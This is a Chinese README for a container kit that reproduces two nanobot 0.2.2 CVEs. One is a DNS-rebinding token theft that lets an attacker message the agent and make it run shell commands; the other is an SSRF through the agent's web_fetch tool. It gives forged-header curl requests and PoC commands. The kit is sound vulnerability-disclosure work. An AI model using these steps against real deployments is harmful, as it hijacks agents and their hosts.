# HKUDS nanobot 0.2.2 —— 复现镜像 + CVE-2026-156859 / CVE-2026-92576 复现交付

本目录是交付根目录：一个 nanobot **0.2.2** 通用复现镜像（`role=repro`，镜像内同时带 0.3.0 修复版作对照），
两条漏洞的 PoC、抓包证据与复现报告：

| CVE | 类型 | 一句话 | 结论 |
|---|---|---|---|
| CVE-2026-156859 | CWE-346（origin 校验错误） | WebUI `/webui/bootstrap` 只校验 loopback 对端、不校验 `Host`/`Origin` 头 → DNS rebinding 可拿到 WebUI/WebSocket token → 给 agent 发消息 → 执行 shell 命令 | PASS |
| CVE-2026-92576 | SSRF（DNS rebinding TOCTOU） | `web_fetch` 的 `validate_url_target` 校验时域名解析为公网、连接时再解析为 `127.0.0.1` → 取回仅监听 loopback 的内部服务内容（0.3.0 用固定 DNS 修复） | PASS |

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定）
- 报告 / PoC / 证据：
  - `REPORT-CVE-2026-156859.md`、`poc/cve-2026-156859.py`、`evidence/CVE-2026-156859.pcap`、
    `evidence/CVE-2026-156859-fixed-control.pcap`
  - `REPORT-CVE-2026-92576.md`、`poc/cve-2026-92576.py`、`evidence/CVE-2026-92576.pcap`、
    `evidence/CVE-2026-92576-fixed-control.pcap`
    （CVE-2026-92576 由种子 CVE-2026-156859 的 NVD/CVE.org 关键词扩展检出，候选文档
    `docs/CVE-2026-156859-nvd-candidates.md`）
  - 校验和与抓包溯源：`evidence/SHA256SUMS`、`evidence/MAP.tsv`

## 镜像

- 交付镜像 tag：`nanobot:0.2.2`；digest：`sha256:1d5cced7edeb5c4f6addfee97b814ef349cf944b38ea032072a371ef2bf8a2c1`
  （653,570,598 字节 ≈ 654 MB，`docker image inspect`）
- 交付 tar：项目根 `nanobot_0.2.2.tar`（704,330,752 字节；`tar_sha256` = `f5bd838424c69af56decd61dc82b4c9f931c93471a6c32efd1a07203c854c826`，见 `MANIFEST.json`）
- 构建：`python:3.12-slim`（经本机配置的镜像加速器拉取）+ GitHub tag `v0.2.2` 源码
  （`pip install /app/src`，`NANOBOT_SKIP_WEBUI_BUILD=1` 跳过 Vite 前端）+
  GitHub tag `v0.3.0` 源码装在独立 venv `/opt/nanobot-030` 作修复版对照。
  镜像内新增文件：`/opt/nanobot-lab/mock_llm.py`（离线 mock LLM，仅 127.0.0.1:18080）、
  `/opt/nanobot-lab/dns_rebind.py`（lab DNS 答复器，仅 127.0.0.1:53）、
  `/home/nanobot/.nanobot/config.json`（0.2.2）、`/home/nanobot/.nanobot030/config.json`（0.3.0）、
  `/usr/local/bin/entrypoint.sh`（root 起 lab DNS/mock/loopback 转发，再 `setpriv` 降权到 uid 1000 起两个 gateway）。
  构建材料与源码分析归档在兄弟目录 `nanobot_0.2.2_build/`（不在交付目录内），其中
  `nanobot_0.2.2_build/docker/Dockerfile` 是完整构建定义。
- 镜像本身不含私有前缀；私有命名空间前缀由构建者本机决定（见下面的自发现命令）。

## 容器布局

| 容器端口 | 含义 |
|---|---|
| `18765` (TCP) | 宿主机发布口 → 容器内 socat → `127.0.0.1:8765` **nanobot 0.2.2** WebUI/WebSocket（受影响） |
| `18766` (TCP) | 宿主机发布口 → 容器内 socat → `127.0.0.1:8766` **nanobot 0.3.0** WebUI/WebSocket（修复对照） |
| `8765` / `8766` | 两个 gateway 的真实监听（均保持上游默认 `127.0.0.1`，不直接对外） |
| `18790` / `18791` | 两个 gateway 的 `/health` 端点（127.0.0.1，不映射） |
| 容器内 `18080` | 离线 mock LLM（127.0.0.1）；其 `GET /health` 在实验里充当"仅 loopback 的内部服务" |
| 容器内 `53/udp` | lab DNS 答复器（127.0.0.1）；`rebind.nanobot.test` 按脚本答公网→公网→loopback→…，其它名字转发 |

**为什么要 socat**：nanobot 默认绑定 `127.0.0.1:8765`（真实受害机上浏览器直连 loopback）。Docker 端口映射会让
宿主机连接在容器内表现为网桥网关 IP（实测 `172.17.0.1`），不是 loopback 对端，漏洞门禁会 403。容器内两个 socat
只做「发布端口 → 127.0.0.1」的 TCP 透传：nanobot 看到的对端是 `127.0.0.1`，`Host`/`Origin` 头原样透传，
socat 不做任何鉴权判断。

## 导入镜像

```bash
docker load -i nanobot_0.2.2.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E '^nanobot:0\.2\.2$' | head -1)
echo "$IMG"                       # nanobot:0.2.2
sha256sum nanobot_0.2.2.tar       # 与 MANIFEST.json 的 image.tar_sha256 / tar_bytes 对照
```

## 启动

```bash
docker run -d --name nanobot-cve156859 \
  -p 127.0.0.1:18765:18765 -p 127.0.0.1:18766:18766 \
  "$IMG"
# 等两个 gateway 就绪（约 5~10 秒），日志里应出现两行 WebSocket server listening
for i in $(seq 1 30); do [ "$(docker logs nanobot-cve156859 2>&1 | grep -c 'WebSocket server listening')" -ge 2 ] && break; sleep 1; done
docker logs nanobot-cve156859 2>&1 | tail -20
docker port nanobot-cve156859    # 18765/tcp -> 127.0.0.1:18765, 18766/tcp -> 127.0.0.1:18766
```

- 不用固定端口时用 `-P`，**每次重新分配宿主端口**，用 `docker port <名字>` 现查；
  注意此镜像有**两个**发布口（18765/18766），PoC 的 `--target` 指向 18765 那个。
- 容器内两个 gateway 以 uid 1000（`nanobot`）运行；WebUI 的 `tokenIssueSecret` 上游默认留空 —— 这正是
  CVE-2026-156859 的前提。容器内 `/etc/resolv.conf` 被 entrypoint 指向 `127.0.0.1`（lab DNS）。
- **安全提示**：镜像里的 WebUI 无登录口令（上游默认），只用于本地复现；不要暴露到公网或不可信网络。

## 一键验证

```bash
# ---- CVE-2026-156859 ----
# 对照：未认证 REST -> 401
curl -s --noproxy '*' -o /dev/null -w '0.2.2 anon GET /api/sessions          -> %{http_code}\n' http://127.0.0.1:18765/api/sessions
# 触发（0.2.2）：伪造 Host/Origin 的 bootstrap -> 200 并发出 nbwt_ token，ws_url 回显攻击者域名
curl -s --noproxy '*' -H 'Host: evil.example' -H 'Origin: http://evil.example' http://127.0.0.1:18765/webui/bootstrap
# 修复对照（0.3.0）：同样的伪造 Host/Origin 请求 -> 403 bootstrap is localhost-only
curl -s --noproxy '*' -i -H 'Host: evil.example' -H 'Origin: http://evil.example' http://127.0.0.1:18766/webui/bootstrap | head -8
# 0.3.0 正常本地浏览器（Host 为 loopback）-> 200
curl -s --noproxy '*' -o /dev/null -w '0.3.0 loopback Host bootstrap      -> %{http_code}\n' -H 'Host: 127.0.0.1:8766' http://127.0.0.1:18766/webui/bootstrap

# ---- 两条漏洞的完整 PoC（经 agent 的 WS 消息；CVE-2026-92576 需要 DNS 空闲 >2s 归零） ----
REPRO_FIXED_TARGET=127.0.0.1:18766 python3 poc/cve-2026-156859.py --target 127.0.0.1:18765
python3 poc/cve-2026-92576.py --target 127.0.0.1:18765 --fixed-target 127.0.0.1:18766
```

动态验证（带抓包 + nonce 绑定，末行应为 `REPRO_VERIFY: PASS`）：

```bash
REPRO_FIXED_TARGET=127.0.0.1:18766 bash <kit>/scripts/repro-verify.sh poc/cve-2026-156859.py \
    --target 127.0.0.1:18765 --cve CVE-2026-156859 --capture-port 18765 --iface lo \
    --update-manifest --project "$PWD" --timeout 120 --force

REPRO_FIXED_TARGET=127.0.0.1:18766 bash <kit>/scripts/repro-verify.sh poc/cve-2026-92576.py \
    --target 127.0.0.1:18765 --cve CVE-2026-92576 --capture-port 18765 --iface lo \
    --update-manifest --project "$PWD" --timeout 180 --force
```

## 已知现象

- **mock LLM**：镜像里没有真实 LLM / API key。`providers.custom` 指向 `127.0.0.1:18080` 的确定性 mock：
  带 `tools` 的 chat 请求里，用户消息的 `CMD<<...>>CMD` → 返回一次 `exec` tool_call；
  `FETCH<<url>>FETCH` → 返回一次 `web_fetch` tool_call；带 `role=tool` 的请求回显工具输出。
  想知道「模型」为何总执行那条命令，看容器内 `/tmp/mock_llm.log`。
  换真实模型：改 `~/.nanobot/config.json` 的 `providers.custom.apiBase/apiKey` 与 `agents.defaults.model`。
- **lab DNS（CVE-2026-92576 用）**：容器 `/etc/resolv.conf` 被 entrypoint 改成 `nameserver 127.0.0.1`；
  `dns_rebind.py` 对 `rebind.nanobot.test` 的 A 查询按脚本答 `public, public, loopback, public, loopback`
  （`public`=`93.184.216.34`，`loopback`=`127.0.0.1`；空闲 2s 后从头开始），AAAA 答 NODATA，
  其它名字转发给容器原 resolver。查询日志 `/tmp/dns_rebind.log`。
  因此容器内的普通域名解析不受影响，但如果 Docker 的原 resolver 不可达，"其它名字"的解析会失败（本实验不需要）。
- **WebUI 静态页面不可用**：镜像用 `NANOBOT_SKIP_WEBUI_BUILD=1` 跳过了 Vite 前端 bundle，`/` 根路径不是 WebUI
  页面（API 路由 `/webui/bootstrap`、`/api/*` 与 WebSocket 正常）。**不要把它当成坏镜像**——本复现用不到 SPA。
- 两个 gateway 各写一份 `~/.nanobot/workspace` 与 `~/.nanobot030/workspace`（0.3.0 的日志前缀是 `[nanobot-030]`）。
- 启动日志里会出现 0.3.0 的 WebUI bundle 提示/警告（无前端源码），属正常。
- 首次 `docker run` 后约 5~10 秒才就绪；容器 PID 1 是 `entrypoint.sh`，`docker stop` 可能需要几秒。

## 这个环境不展示什么（边界）

- 只覆盖 `tokenIssueSecret`/`token` 为空、`host=127.0.0.1`（上游默认）的部署；secret 非空或 `host=0.0.0.0`
  的部署未测。
- 只测了 0.2.2（受影响）与 0.3.0（修复对照）；容器内 socat 是 Docker 网络适配，真实部署不需要。
- CVE-2026-92576 的 DNS rebinding 用容器内脚本化 DNS 模拟（不访问外网）；真实攻击依赖攻击者控制的短 TTL
  域名与时序；内部目标只用了一个 loopback HTTP 服务（未测云 metadata/RFC1918）。
- 公告与实测的差异（CVE-2026-92576：0.2.2 的 `_validate_url_safe` 能拦住字面私网 IP，可利用的是 DNS
  rebinding TOCTOU）见 `REPORT-CVE-2026-92576.md` §2。
- agent 的 shell / web_fetch 动作由离线 mock 触发；nanobot 的鉴权/工具/会话代码均为上游原样。
- 证明的是容器内 `uid=1000(nanobot)` 的行为，不涉及容器逃逸或宿主提权。
- 详见两份报告的 §2/§7。

## 状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-156859 | PASS | 92 | evidence/CVE-2026-156859.pcap | poc/cve-2026-156859.py | REPORT-CVE-2026-156859.md | nanobot 0.2.2 loopback /webui/bootstrap with forged Host: evil.example + Origin: http://evil.example returned 200 and issued an nbwt_ token (ws_url=ws://evil.example/); token upgraded WebSocket chat_id=38e6558b-732e-4d5b-a4a3-b05898b4d521, agent exec ran the message command (nonce RV-a7cfc3a2d426abb00f781652 in reply), and the same token read /api/sessions + session transcript + shell-written file; unauthenticated/bogus-token REST and tokenless WS were 401; fixed 0.3.0 bootstrap with same forged headers -> HTTP 403 |
| CVE-2026-92576 | PASS | 58 | evidence/CVE-2026-92576.pcap | poc/cve-2026-92576.py | REPORT-CVE-2026-92576.md | nanobot 0.2.2 WebFetchTool SSRF via DNS rebinding: literal http://127.0.0.1:18080/health blocked ('Blocked: 127.0.0.1 resolves to private/internal address'), but the same loopback-only service reached through http://rebind.nanobot.test:18080/health (validated as public 93.184.216.34, connected to 127.0.0.1) returned the internal body (ok=true, models=['mock-model']) through the agent web_fetch tool; fixed 0.3.0 refused the same rebinding fetch with 'Blocked: rebind.nanobot.test resolves to private/internal address 127.0.0.1' |

总计 2 条：PASS=2 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
